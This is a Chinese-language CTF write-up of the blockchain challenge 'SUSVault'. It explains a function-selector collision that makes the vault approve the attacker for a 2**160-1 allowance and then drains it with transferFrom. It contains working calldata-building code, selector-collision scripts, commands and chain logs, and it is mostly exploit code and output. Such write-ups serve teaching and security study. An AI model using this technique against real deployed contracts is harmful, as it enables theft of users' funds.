# [SUSCTF@2026 274] SUSVault — Writeup

## 题目与已知条件

- **题号 / 名称 / 分类 / 难度 / 分值**：274 SUSVault / BlockChain·Medium / 600（题面页动态分显示 `589分`；本题台账记 `initial 600 / min 300 / decay 25`）
- **赛事**：SUSCTF@2026 正赛（平台 `ctf.seusus.com`，`game_id=9`；队伍 Lucifer / team 239）
- **出题人**：zysgmzb（逐字取自题面 `> 出题人：zysgmzb`）
- **授权目标 / 附件**：`exp/seusus-ctf/chal/9/274-SUSVault/SUSVault_attachment.zip`（**13,608 B**，sha256 `5482620018be811a86e0742469669a4332dae2b39414085dfc0ad5845736b299`），解包到 `exp/seusus-ctf/274-SUSVault/src/SUSVault/`：
  - `src/SUSVault.sol` —— 题目本体（**69 行**，2,499 B，sha256 `f88bb73f06776bae0f6a2ddae2ef95aea428929f2bdf3a20c572caabca58408e`）
  - `src/Setup.sol` —— 部署器 + 判据（**23 行**，708 B）
  - `src/SUSToken.sol` —— OZ ERC20 标准币，`mint 100 ether` 给 Setup（**10 行**，274 B）
  - `src/MiniAccount.sol` —— 诱导用的「自定义账户」模板（**34 行**，864 B，末尾一句 `// your function...`）
  - `interface/IAccount.sol`（10 行，363 B）、`interface/ISUSVault.sol`（14 行，615 B）、`openzeppelin/contracts/token/ERC20/ERC20.sol`（305 行，10,800 B，OZ **v5.5.0 原版已逐行核对无改动**）
- **题面原文**（`exp/seusus-ctf/chal/9/274-SUSVault/题面.md`，149 B，sha256 `8daef153dccd5a23b1a397b7f6c46bdc0cfa03cc0aa1cb4ed61315a6bc7e8934`）：

  > # [274] SUSVault  (BlockChain/Medium) 589分
  >
  > 神秘的SUS金库居然让自定义账户持资，就是检查有点繁琐...
  >
  > > 出题人：zysgmzb

- **判据**（`Setup.sol:20-22`）：`isSolved() = token.balanceOf(address(vault)) == 0` ⇒ 必须让**金库自己**把 100 ether 交出来
- **容器真值**（2026-10-16 真机，`container_rpc.log`）：镜像 `susvault:ret.sh.cn/shadowed:latest`，8080/http，链是**容器内 anvil**（`web3_clientVersion` → `anvil/v1.5.0`），`chainId = 0x7a6a = 31338`，选手 EOA 只有 0.01 ETH 付 gas；`GET /instance` 给 `rpc_path = /rpc/ue_q6uAU06PrjxBmDch-CoD0UG2MLLEA`（**JSON-RPC 与页面同端口 8080，不用另开隧道**）、`target_address = 0x96B6Bf20b676D3Ef542D92d59b2671E24f817444`、`token_address = 0x5731F09924164D2a566Cc252A69F93AFEBc0A063`、`player_address = 0xB69a33A6BBAA4ae567693B9fbEDE62516e309637`
- **Flag 格式要求**：小写前缀 `susctf{...}`（**不是** `SUSCTF{`）；题面无大小写说明，按平台默认**逐字**提交；本题 flag 长 **84 字符**

## 关键事实（初始盘点）

每条都是「命令/请求 → 回显 → 由此确定的事实」：

- `python sel_check.py` → 两个集合的选择器求交，逐字片段 `095ea7b3  approve(address,uint256)  <<< COLLISION` ⇒ **金库对 account 调的 5 个 `check_*`，4 字节选择器全是 ERC20 的函数**：`check_758943514()`=`0x06fdde03`(name)、`check_2014310915()`=`0x95d89b41`(symbol)、`check_2649843279()`=`0x313ce567`(decimals)、`check_6476550127(uint256,address)`=`0x095ea7b3`(**approve**)、`check_7007751896(uint256)`=`0x70a08231`(balanceOf)。
- `python mock_bisect.py` → `mock_bisect.log` 里 5 条低级 call 逐条 `status=1 ok=1`，其中 `[3] 0x095ea7b3 approve(uint256,address) status=1 ok=1 retSize=32 ret=0000000000000000000000000000000000000000000000000000000000000001` ⇒ **被调方（token）完全吃这套 calldata，`approve` 还回 `true`**；但同一份日志里 `[*] register(token) status=0 gas=24600`、`[*] allowance[vault][atk] = 0` ⇒ 失败点不在 callee，另找。
- `python diag.py` → `diag.log`：`OK register ABI(token,atk,0x0,0) status=1 gasUsed=65910` 对上 `REV register 手写(token,atk,MAX,0) execution reverted: b'' status=0 gasUsed=24600`，两条**只差 `param2`** ⇒ **`param2` 声明是 `address`，solc 入口 ABI 解码校验地址高 96 位为 0，传 `uint256.max` 会被自家 dispatcher 先 revert**（`24600` 只够固有 gas + 一次冷 SLOAD，还没走到外部调用）。
- `python local_verify.py` → `local_verify.log`：`[+] compiled Setup, bytecode 13572 bytes` → `[*] vault SUS = 100.0 ether ; isSolved=False` → `[+] allowance[vault][attacker] = 1461501637330902918203684832716283019655932542975` → `[*] vault SUS after = 0` → `[+] LOCAL VERIFY: PASS` ⇒ 漏洞机制在真链（py-evm）上闭环。
- 真机 `eth_call` `balanceOf(vault)`(0x70a08231) → `0x0000000000000000000000000000000000000000000000056bc75e2d63100000` = **100e18**（`container_rpc.log:173-174`）⇒ 起手 100 ether 全在金库名下（`totalSupply` 也在金库）。
- 真机 `eth_call` 对 target 打 `0xfbfa77cf`(`vault()`) → `{"code": 3, "message": "execution reverted", "data": "0x"}`（`container_rpc.log:41-42`）；打 `0xfc0c546a`(`token()`) 正常 ⇒ **真机 `target_address` 是 SUSVault 本体，不是 Setup 包装器**。
- 真机 TX1 `0xd78d79a1291effcee8dfbdd83a40f938a61bbb3da4e0e8ed017dbe4e746138c7` 收据 → `"status": "0x1"`、`"cumulativeGasUsed": "0x14565"`(83301)，`logs[0].topics[0] = 0x8c5be1e5ebec7d5bd14f71427d1e84f3dd0314c0f7b2291e5b200ac8c7c3b925`（**Approval**）、`topics[1] = vault`、`topics[2] = player`，`data = 0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff`（`container_rpc.log:156-159`）⇒ **金库亲自把 2**160-1 的额度授给了选手**。
- 真机 `eth_call` `allowance(vault, player)`(0xdd62ed3e) → `0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff` = **1461501637330902918203684832716283019655932542975**（`container_rpc.log:164-165`）⇒ 额度确实在链上，不是本地模拟的幻觉。
- 真机 TX2 `0xb84a2aa50042ddc27ae9623f89f3d5777187e7c4f4b6b3005dee0f95e93aade4` 收据 → `"status": "0x1"`、`"cumulativeGasUsed": "0xce85"`(52869)、`topics[0] = 0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef`（**Transfer**）、`data = 0x…056bc75e2d63100000`（`container_rpc.log:203-204`）；随后 `balanceOf(vault)` → `0x0`（`:209-210`）、`balanceOf(player)` → `0x…056bc75e2d63100000` = 100e18（`:218-219`）⇒ 金库清零、代币全到选手手里。
- 真机 `### GET /flag` → `RES 200 {"solved": true, "flag": "susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}"}`（`container_rpc.log:223-225`）⇒ 84 字符 flag 逐字到手。
- 平台 `GET /api/game/9/challenge/274/env` → `{"name":"susvault","tag":"ret.sh.cn/shadowed:latest","port":8080,"app_protocol":"http","internet":false}`；`GET /api/game/9/challenge/274/instance` → **HTTP 403 `permission denied`** ⇒ 平台 API 是主控的地盘，容器开槽与真机抓包由主控执行、本线只读题面与 env。

## 关键假设（可证伪）

| # | 假设 | 验证方式 | 结论 |
|---|---|---|---|
| 1 | 「自定义账户」得自己写一个实现 `IAccount` 的合约（题面 `MiniAccount.sol` 末尾 `// your function...` 的诱导） | 读 `MiniAccount.sol` 全文（34 行）后，把 account 直接填 **token 地址**，本地与真机各跑一遍 | ❌ **证伪**：account=token 时 5 个 check 全由 ERC20 顺手满足，`local_verify.log` `TX1 register(token) status=1 gas=86050`、真机 TX1 `0xd78d79a1…` status=1 ⇒ 自写账户对拿钱毫无帮助 |
| 2 | 5 个 `check_*` 的 4 字节选择器与 ERC20 标准函数碰撞 | ① `sel_check.py` 对「被调签名集」与「ERC20/ERC721 候选集」各算 `keccak256(sig)[:4]` 求交；② `mock_bisect.py` 用低级 call 把 5 个选择器逐条打到 token 上记 `(ok, ret)` | ✅ **证实**：5 个选择器全部命中（`06fdde03/95d89b41/313ce567/095ea7b3/70a08231`），callee 侧逐条 `status=1 ok=1`，`approve` 回 `…0001` |
| 3 | 撞上的 `approve` 里 owner 是**金库自己**（额度算金库的钱） | 真机 `eth_call allowance(vault, player)` 直读；并在 TX1 收据里查 Approval 事件的 `topics[1]` | ✅ **证实**：`allowance` 回 `0x…ffffffffffffffffffffffffffffffffffffffff` = 2**160-1；收据 `topics[1] = 0x…96b6bf20…`（vault）⇒ `msg.sender` 是 vault，被授权的是金库余额 |
| 4 | `param2` 可以传 `type(uint256).max` 把额度拉满 | `diag.py` 做 ABI 编码路径与手写 calldata 两条对照（唯一变量 = `param2` 的值） | ❌ **证伪**：`0x0` → `status=1 gasUsed=65910`；`0xffff…ff`(MAX) → `execution reverted: b''`、`status=0 gasUsed=24600` ⇒ 上限只能是 `2**160-1`（≈1.46e48，仍 ≫ 100 ether） |
| 5 | 金库出金有常规路：`withdraw` / `HelpWithdraw` / `deposit` 组合 | 读 `SUSVault.sol:47-68` 逐条算可达性（谁能写 `balances`、`admin` 是谁、Setup 有没有回调点） | ❌ **证伪**：`balances` 只有 `deposit` 能写，而 `deposit` 要 `token.transferFrom(msg.sender, …)` 真转账 —— 全世界只有金库持有 100 ether ⇒ `withdraw`/`deposit` 恒不可达；`admin` 是 `Setup` 合约自身且 `Setup.sol` 没有任何函数调 `HelpWithdraw`/`changeAdmin` ⇒ 这两条是死代码 |
| 6 | 真机 `target_address` 是本地假设里的 Setup 包装器（先 `Setup.vault()` 再打 vault） | 对 target 分别 `eth_call` `vault()`(0xfbfa77cf) 与 `token()`(0xfc0c546a) 做判型 | ❌ **证伪**：`vault()` → `{"code":3,"message":"execution reverted","data":"0x"}`；`token()` 正常 ⇒ 没有 Setup 包装，target 自己就是 SUSVault，直接对它打 |
| 7 | `transferFrom(vault, player, 100e18)` 一次清空 ⇒ `isSolved()` 成立 ⇒ `/flag` 出旗 | 真机 TX2 收据 `status=0x1` + Transfer 事件 + 事后 `balanceOf` 双向核对 + `GET /flag` 的 `solved` 字段 | ✅ **证实**：vault `100e18 → 0x0`、player `→ 100e18`、`GET /flag` 回 `{"solved": true, "flag": "…"}` |
| 8 | EOA 也能冒充 account（负向对照） | `local_verify.py` 里的负向对照（EOA 当 account 调 `register`） | ❌ **证伪**（判据错误、结论作废）：当轮把"没抛异常"当成了成功，而 eth-tester 对 `status=0` **不抛异常** ⇒ 该条不算结论；负向事实改由 `mock_bisect.log` 的 `register(token) status=0 gas=24600` 给出（EOA 无代码 ⇒ 返回值拿不到） |
| 9 | 生产代码路径（`send_raw_tx` 真签名裸交易）与本地解锁路径行为一致，两条都能把链打通 | `verify_prod_path.py` 用**真签名裸交易**在 py-evm 上重跑同一条链（现场新造 EOA），另起 anvil 1.8.5 + `cast` 复核 | ✅ **证实**：`PROD-PATH VERIFY: PASS`（tx `64dbc58d…` / `7f483b03…`，gasUsed 86050/53626）；anvil 那套 `isSolved()(bool)` → `true`、`balanceOf(vault)` → `0` |

## 实际步骤与命令

### 1. 选择器对撞：两集合 `keccak256(sig)[:4]` 求交

```python
# sel_check.py（真实文件，1,074 B，sha256 5a1a74ba8110a4b9832e4686b64f2fe6922cd8addf2da65b64819b75d3057918）
from Crypto.Hash import keccak
def sel(sig):
    k = keccak.new(digest_bits=256); k.update(sig.encode()); return k.hexdigest()[:8]
checks = ["check_758943514()","check_2014310915()","check_2649843279()",
          "check_6476550127(uint256,address)","check_7007751896(uint256)"]
vault = ["balanceOf(address)","isRegistered(address)","register(address,uint256,address,uint256)",
         "deposit(address,uint256)","withdraw(uint256)","HelpWithdraw(address)","changeAdmin(address)",
         "admin()","token()","owner()","vault()","INITIAL_VAULT_BALANCE()","isSolved()",
         "transfer(address,uint256)","transferFrom(address,address,uint256)","approve(address,uint256)",
         "totalSupply()","allowance(address,address)","name()","symbol()","decimals()","mint(address,uint256)","burn(uint256)"]
print("== check selectors ==")
cs = {}
for c in checks:
    h = sel(c); cs[h]=c
    print(f"  {h}  {c}   dec={int(h,16)}")
print("== candidate targets ==")
for v in vault:
    h = sel(v)
    mark = "  <<< COLLISION" if h in cs else ""
    print(f"  {h}  {v}{mark}")
```

```bash
python sel_check.py                      # 工作目录 = exp\seusus-ctf\274-SUSVault\
```

观察：回显里 5 个 check 的选择器与 `name()`/`symbol()`/`decimals()`/`approve(address,uint256)`/`balanceOf(address)` 逐一撞上，关键那行带标记 `095ea7b3  approve(address,uint256)  <<< COLLISION` ⇒ 破题点确定：**不用写账户合约，把 account 设成 token 自己的地址**。（该脚本完整 stdout 当时未落盘，逐字片段见 `evidence-index.md` 证据表第 1 行。）

### 2. callee 侧逐条验证，先把「被调方有问题」这条排掉

```bash
python mock_bisect.py                    # → mock_bisect.log
```

观察：`mock=0x153b84F377C6C7a7D93Bd9a717E48097Ca6Cfd11` 上的 5 条低级 call 全 `status=1 ok=1`：`[0] 0x06fdde03 name()`/`[1] 0x95d89b41 symbol()` 回 96 B 动态串、`[2] 0x313ce567 decimals()` 回 `…0012`(18)、`[3] 0x095ea7b3 approve(uint256,address)` 回 `…0001`(true)、`[4] 0x70a08231 balanceOf(uint256)` 回 `…0000`。但同文件 `[*] register(token) status=0 gas=24600`、`[*] allowance[vault][atk] = 0` ⇒ **token 完全吃这套 calldata，register 失败的原因在调用方**。

### 3. 参数隔离：定位 `param2` 的入口 ABI 解码坑

```bash
python diag.py                           # → diag.log
```

观察（标签原文是 GBK 乱码，值逐字）：`SUSVault ABI 函数名 = ['HelpWithdraw','admin','balanceOf','changeAdmin','deposit','isRegistered','register','token','withdraw']`；`0x81f5fe7b` 三行相等（ABI 编码头 / 手写选择器 / keccak 结果）⇒ 选择器没算错。对照组：`OK register ABI(token,atk,0x0,0) status=1 gasUsed=65910` vs `REV register 手写(token,atk,MAX,0) execution reverted: b'' status=0 gasUsed=24600` —— **唯一变量是 `param2`，`0x0` 能过、`0xffff…ff` 不能过** ⇒ 结论：`param2` 声明为 `address`，solc 入口解码校验高 96 位为 0，正解是 `2**160-1`（也是本题唯一真正的坑）。

### 4. 本地真链端到端（py-evm / eth-tester）

```powershell
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\local_verify.py    # → local_verify.log
```

观察：`[+] compiled Setup, bytecode 13572 bytes`（solc 0.8.28 编译原题源码成功）→ `[*] Setup @ 0xF2E2…395b`、`token=0x4F9D…1859`、`vault=0xb839…9949`，且 `vault.admin = Setup`（`new SUSVault` 里 `msg.sender` 是 Setup 合约自身，不是部署者 EOA）→ `[*] vault SUS = 100.0 ether ; isSolved=False` → `TX1 register(token) status=1 gas=86050` → `[+] allowance[vault][attacker] = 1461501637330902918203684832716283019655932542975` → `TX2 drain status=1 gas=53626` → `[*] vault SUS after = 0`、`[*] attacker SUS = 100.0 ether`、`[*] isSolved = True` → `[+] LOCAL VERIFY: PASS`。

### 5. 生产代码路径：真实签名的裸交易（不是 eth-tester 的解锁捷径）

```powershell
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\verify_prod_path.py   # → verify_prod_path.log
```

观察：现场新造 EOA `0x8C1bc39Cf2bE1dc87aFBd46c7b5b8A9863A538b0`（pk `bc0327…ef22`），TX1 calldata 明文可见 `0x81f5fe7b` + token + player + `0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff` + `0…0`；`[+] register(token) tx=64dbc58d67ba248689a5cacd1c08e57113cd4a7452c794f38574c19f6eaec426 status=1 gasUsed=86050`、额度同为 `1461501637330902918203684832716283019655932542975`、`[+] drain vault tx=7f483b03143a9f15323a8bece2498480329c178308d9da5f82ebedf7435dbaef status=1 gasUsed=53626`、`[*] isSolved (after) = True` ⇒ **`send_raw_tx` 这条生产路径同样通**。

### 6. 本地两笔 calldata 的手拼方式（绕开客户端 ABI 校验）

```python
from eth_utils import keccak
sig = lambda s: keccak(text=s)[:4]
w   = lambda x: int(x).to_bytes(32, "big")
ALLOW = 2**160 - 1        # = 1461501637330902918203684832716283019655932542975

# TX1 → to = vault
data1 = sig("register(address,uint256,address,uint256)") \
        + w(token) + w(player) + w(ALLOW) + w(0)
# TX2 → to = token
data2 = sig("transferFrom(address,address,uint256)") \
        + w(vault) + w(player) + w(100 * 10**18)
```

观察：`sig("register(address,uint256,address,uint256)") = 0x81f5fe7b`、`sig("transferFrom(address,address,uint256)") = 0x23b872dd`，与真机实际发出的两笔交易选择器（第 9 步解码）逐字相同 ⇒ 手拼 calldata 没有走样。（三个变量 `token` / `player` / `vault` 就是三个地址，真机取值见「关键事实」，本地取值见 `local_verify.log`。）

### 7. 第二套独立 EVM（foundry anvil 1.8.5）+ `cast` 独立复核

```bash
# anvil / cast 复用同队 273-SUSBank 已下好的 foundry（anvil 1.8.5 / cast 1.8.5），只读执行、未改其文件
exp\seusus-ctf\273-SUSBank\bin\foundry\anvil.exe --port 18545
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\anvil_deploy.py    # → anvil_deploy.log
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\exploit.py --rpc http://127.0.0.1:18545 --pk <anvil pk> --setup <setup>
```

观察：`anvil_rehearsal.log` —— `[*] rpc=http://127.0.0.1:18545 chainId=31337 block=1`、`setup=0x5FbDB2315678afecb367f032d93F642f64180aa3`、`token=0xa16E02E87b7454126E5E10d957A927A7F5B5d2be`、`vault=0xB7A5bd0345EF1Cc5E66bf61BdeC17D2461fBd968`、`[*] vault SUS balance = 100000000000000000000 (100.0 ether)`、`[+] register(token) tx=674bab59e072c05d679b70e6cdaf90df84a188992c6340b33518246c82e655fd status=1 gasUsed=86050`、`[+] drain vault tx=25aa5caa044dcceb1f1688c16b827b02cbc03b60e777a98660227e46d0e0694f status=1 gasUsed=53626`、`[*] vault balance after = 0`、`[*] player balance = 100000000000000000000`、`[*] isSolved (after) = True`。第二套 EVM 上另用 `cast` 直接读链：

```bash
cast call 0x5FbDB2315678afecb367f032d93F642f64180aa3 "isSolved()(bool)" --rpc-url http://127.0.0.1:18545
# → true
cast call 0xa16E02E87b7454126E5E10d957A927A7F5B5d2be "balanceOf(address)(uint256)" \
     0xB7A5bd0345EF1Cc5E66bf61BdeC17D2461fBd968 --rpc-url http://127.0.0.1:18545
# → 0        （源记录此处 rpc-url 写作 `…`，端口取自同段第一条与 anvil_rehearsal.log:1）
```

观察：`true` / `0` 与 `anvil_rehearsal.log` 的 `isSolved (after) = True`、`vault balance after = 0` 一致 ⇒ 第三方工具复核通过。另外 `anvil_rehearsal2.log` 是幂等复跑：`isSolved (before) = True`、跳过 TX1/TX2，仍报 `SOLVED` ⇒ 脚本可重入。

### 8. 真机：起隧道 → 两笔交易 → `GET /flag`

```powershell
# ① 开隧道（主控侧）：把容器 8080 桥到本地 18080
node exp\mcp-browser\wsrx-lite.mjs <traffic> 8080 18080
# ② 一把梭：读 /instance → 需要就 POST /environment/start → 两笔交易 → GET /flag
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\solve_direct.py
```

观察：真机探测（`rerun.log` 逐字）`[*] GET /instance -> HTTP 200`、`[*] rpc=http://127.0.0.1:18080/rpc/ue_q6uAU06PrjxBmDch-CoD0UG2MllEA`、`[*] target(setup)=0x96B6Bf20b676D3Ef542D92d59b2671E24f817444`、`[*] token=0x5731F09924164D2a566Cc252A69F93AFEBc0A063`、`[*] player=0xB69a33A6BBAA4ae567693B9fbEDE62516e309637`、`[*] chainId=31338 block=1 player_eth=0.01` ⇒ 隧道通、实例在跑；因为真机判型（见「关键事实」与「失败与调整」：对 target 调 `vault()` 空 revert、调 `token()` 正常）证明 target 就是 SUSVault 本体，`solve_direct.py` **跳过 `exploit.py` 里的 Setup 探针**，直接对 target 打两笔。

链上与出旗（`container_rpc.log` 节选：长行省略、仅保留判据字段；逐字片段）：

```text
### GET /instance
REQ 
RES 200 {"state": "idle", "instance": null}
### POST /environment/start
REQ {}
RES 202 {"state": "starting", "instance": null}
### GET /instance
RES 200 {"state": "running", "instance": {"rpc_path": "/rpc/ue_q6uAU06PrjxBmDch-CoD0UG2MllEA", "target_address": "0x96B6Bf20b676D3Ef542D92d59b2671E24f817444", "token_address": "0x5731F09924164D2a566Cc252A69F93AFEBc0A063", "player_address": "0xB69a33A6BBAA4ae567693B9fbEDE62516e309637", "player_private_key": "0x8a7be5fd0128d0754f2b8c09868cc55ee8cb44768b5caa89eea3f580a6f7ff74"}}
RES 200 {"jsonrpc": "2.0", "id": 0, "result": "anvil/v1.5.0"}                 ← web3_clientVersion
RES 200 {"jsonrpc": "2.0", "id": 31, "result": "0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff"}   ← allowance(vault, player) = 2**160-1（TX1 之后）
RES 200 {"jsonrpc": "2.0", "id": 28, "result": "0xd78d79a1291effcee8dfbdd83a40f938a61bbb3da4e0e8ed017dbe4e746138c7"}   ← TX1
RES 200 {"jsonrpc": "2.0", "id": 29, "result": {"type": "0x2", "status": "0x1", "cumulativeGasUsed": "0x14565", "logs": [{… "topics": ["0x8c5be1e5ebec7d5bd14f71427d1e84f3dd0314c0f7b2291e5b200ac8c7c3b925", "0x00000000000000000000000096b6bf20b676d3ef542d92d59b2671e24f817444", "0x000000000000000000000000b69a33a6bbaa4ae567693b9fbede62516e309637"], "data": "0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff" …}]}}
RES 200 {"jsonrpc": "2.0", "id": 43, "result": "0xb84a2aa50042ddc27ae9623f89f3d5777187e7c4f4b6b3005dee0f95e93aade4"}   ← TX2
RES 200 {"jsonrpc": "2.0", "id": 44, "result": {"type": "0x2", "status": "0x1", "cumulativeGasUsed": "0xce85", "logs": [{… "topics": ["0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef", "0x00000000000000000000000096b6bf20b676d3ef542d92d59b2671e24f817444", "0x000000000000000000000000b69a33a6bbaa4ae567693b9fbede62516e309637"], "data": "0x0000000000000000000000000000000000000000000000056bc75e2d63100000" …}]}}
RES 200 {"jsonrpc": "2.0", "id": 46, "result": "0x0000000000000000000000000000000000000000000000000000000000000000"}   ← balanceOf(vault) = 0
RES 200 {"jsonrpc": "2.0", "id": 49, "result": "0x0000000000000000000000000000000000000000000000056bc75e2d63100000"}   ← balanceOf(player) = 100e18
### GET /flag
RES 200 {"solved": true, "flag": "susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}"}
```

### 9. 真机 calldata 解码复核（把两笔交易拆开看）

```bash
python decode_real_tx.py                 # → decode_real_tx.log
```

观察：TX1 `selector = 0x81f5fe7b`、`arg0 = 0x…5731f09924164d2a566cc252a69f93afebc0a063`(token)、`arg1 = 0x…b69a33a6bbaa4ae567693b9fbede62516e309637`(player)、`arg2 = 0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff = 1461501637330902918203684832716283019655932542975`(2**160-1)、`arg3 = 0`；TX2 `selector = 0x23b872dd`、`arg0 = 0x…96b6bf20b676d3ef542d92d59b2671e24f817444`(vault)、`arg1 = 0x…b69a33a6…`(player)、`arg2 = 100000000000000000000`(100e18)。⇒ 真机实际发的就是这两条 calldata，与本地脚本构造一致；`arg2` 是 `0x000…0000ffff…ff`（高 96 位补零）正是 `address` 型的编码，与第 3 步的 ABI 结论互为印证。

### 10. flag 逐字核验（双来源 byte 级对撞）

```bash
python extract_flag.py                   # → flag_verify.log；并写 FLAG.txt
```

观察：`来源① container_rpc.log` 与 `来源② 工作区 flag-ledger` 两行逐字相同，`len : 84`、`solved : True`、`byte-identical : True`，随后 `[+] 已写 FLAG.txt（逐字，无改动）`、`[+] FLAG = susctf{…}` ⇒ 结论落盘，不由人手抄。

## 证据与产物路径

以下路径均在写本文档前用 `Test-Path` + `Get-FileHash` 逐个核过（路径相对工作区根 `D:\AI\deepseek harness\dsh666\`；大小为字节，sha256 小写）：

- `exp\seusus-ctf\274-SUSVault\container_rpc.log` —— **真机 RPC 铁证全文**（225 行 `### REQ/RES`），flag 第一现场在第 225 行（25,399 B，`9557605d638c320687609a188547d223152f1e858ccce9cad4c46eda654048b7`）
- `exp\seusus-ctf\274-SUSVault\FLAG.txt` —— 逐字写出的 flag（**85 B = 84 字符 + LF**，`3ccd0f009c23b2abaed181abc8ad9659f46ff2967b14fcb31f1ece2e86d61f2f`）
- `exp\seusus-ctf\274-SUSVault\flag_verify.log` —— 双来源 byte 级对撞回显（516 B，`14d1e97f3465045ca73e544d6bdb03c470e2c92340461ab29bf996f554f95952`）
- `exp\seusus-ctf\274-SUSVault\decode_real_tx.log` —— 真机两笔裸交易解码（32 位十六进制选择器/dargs，4,251 B，`eccf37b1d4f95182324a963f5b3fee66cafa1a3740d1f1769a98d2ac74a6b2bc`）
- `exp\seusus-ctf\274-SUSVault\rerun.log` —— 真机探测回显（`/instance` 200 + chainId + player ETH，693 B，`d7708a0b6c20055108cd81e0b15076795a6a6fbe8cb7883a7b9fa36311bf826d`）
- `exp\seusus-ctf\274-SUSVault\local_verify.log` —— py-evm 端到端 `LOCAL VERIFY: PASS`（1,320 B，`fe2dd2fff63698dd0f78993111d1a61f926e87e5532fc6b56e7dcb8cac7e74f0`）
- `exp\seusus-ctf\274-SUSVault\verify_prod_path.log` —— 签名裸交易路径 `PROD-PATH VERIFY: PASS`（1,518 B，`ba251188d49fa1b0386285a62530e941f97ee6f982d5bdaebc27e405e2cf1ac8`）
- `exp\seusus-ctf\274-SUSVault\anvil_rehearsal.log` —— 第二套 EVM（anvil 1.8.5，chainId 31337）编排全程（1,359 B，`8edffe4c171e3df21b88c1a8612e7346712053d981558bc9a222bf1d05eae966`）
- `exp\seusus-ctf\274-SUSVault\anvil_rehearsal2.log` —— 幂等复跑（跳过 TX1/TX2 仍 `SOLVED`，1,359 B，`6d5c45e1e5514175204464b63c9987a62e9709d28fbd3f5f2a2555c0a8c4b5ac`）
- `exp\seusus-ctf\274-SUSVault\anvil_deploy.log` / `anvil_deploy2.log` —— anvil 部署回显（各 281 B，`40947b05dee661d64203bdef74366c87de77d51d9acbebfa49749ddecc21f1e5`）
- `exp\seusus-ctf\274-SUSVault\mock_bisect.log` —— 5 个碰撞选择器 callee 侧逐条 `ok=1`（1,020 B，`feecce1f06120ff51740714e9a586578300135b01638f457f59b7ab8b6c0d96e`）
- `exp\seusus-ctf\274-SUSVault\diag.log` —— `param2=address` ABI 陷阱对照（1,329 B，`a36721b64f52c0172d868cc855ae2209cfe8e55ec1a066faca1a433e2f4118a1`）
- `exp\seusus-ctf\274-SUSVault\solve_direct.py` —— 真机一键利用（4,596 B，`92c30eea9a36895528fef3bcc57e0093d4ffe3c79560f9ac6ecd4563b4ef9e20`）
- `exp\seusus-ctf\274-SUSVault\exploit.py` —— 通用利用核心 + 容器探测/刨取（15,573 B，`dc1a0a80377ac6ab1a219bd1ccbf02d99fb5404ce4deb1432d570c4f065a9900`）
- `exp\seusus-ctf\274-SUSVault\sel_check.py` —— 选择器对撞（1,074 B，`5a1a74ba8110a4b9832e4686b64f2fe6922cd8addf2da65b64819b75d3057918`）
- `exp\seusus-ctf\274-SUSVault\extract_flag.py` —— flag 双来源逐字复核（2,177 B，`aa8266e5c39aa2874c423e597e48d66871bb45bb7c5e14a60ec6c568695b9a7b`）
- `exp\seusus-ctf\274-SUSVault\decode_real_tx.py`（2,108 B，`46f9ea186cfee80337865d479228a2a8deead456a8734e1d0f04b481a38ccbd`）、`local_verify.py`（5,753 B，`48c43dc20558c79d96bf00155f6bddf8e62a9b15246b908423e9b59610093b9a`）、`verify_prod_path.py`（1,774 B，`2e0c187b723113a5ddddcfbf7a661ac9d46a4cb9b60d0086fe96b642d13b8e79`）、`anvil_deploy.py`（2,301 B，`ff0c7965141b30b47a725eff5c363de325b25630478be1a466c54fb99b65cee9`）、`mock_container.py`（3,674 B，`a453b41bad78c940f9cddbc7a398f716467a390f1c1e66962efd663b11cdcd65`）、`solve_container.py`（6,512 B，`29bbee16f0730a4d45d8c33752cfd48c82f6f9e221bf72fc06c4e813b7be2d39`）、`debug_local.py`（2,888 B，`c80fea79bc0eb0d7b39e863e5e54b9e1749e5b55bc7057df70b050b1b3f5ad21`，已被 `mock_bisect.py`/`diag.py` 取代）、`grab_flag.py`（3,183 B，`84a9b62ca1a4ca8612a73b2bb2d75d2d674b183a7072737f4e49368e9e382da4`，源记录未说明用途）
- `exp\seusus-ctf\274-SUSVault\container_app.js` —— 主控投放的容器前端，`rpc_path`/`target_address`/`token_address`/`player_address`/`player_private_key` 与 `POST /environment/{start,reset,stop}`、`GET /flag` 的接口形状来源（8,047 B，`43062893e4e80c908aa5d34d4cae012fdf0a010178a8795a4366542917d983f5`）
- `exp\seusus-ctf\274-SUSVault\src\SUSVault\src\SUSVault.sol`（2,499 B，`f88bb73f06776bae0f6a2ddae2ef95aea428929f2bdf3a20c572caabca58408e`）、`Setup.sol`（708 B，`d8266b9b84c0219e79ff3d37563e295355c06b6aab669849a4f325d7de9e1d0e`）、`SUSToken.sol`（274 B，`a1ceb76fd81b500abf8a85961eac8db42a2a2bbae45b63f6bcd0fe6326d0f635`）、`MiniAccount.sol`（864 B，`aa0f8b0aece2789fd72f33ff087eda6e664cdf7d03914469abd5d08c7c96126b`）、`interface\IAccount.sol`（363 B，`5c89925cbc20a630860fe27243af1284171ac0a158e43773d9a60a1777009dfb`）、`interface\ISUSVault.sol`（615 B，`16ba42fe76fd0d3cdd8b8e241e4ad2635e754b32b5c8607289396a921507d781`）、`openzeppelin\contracts\token\ERC20\ERC20.sol`（10,800 B，`50f34ae16a067a41c2c1091445d11d63788e54c717677cb6d6b0e4cdea2ad21d`）
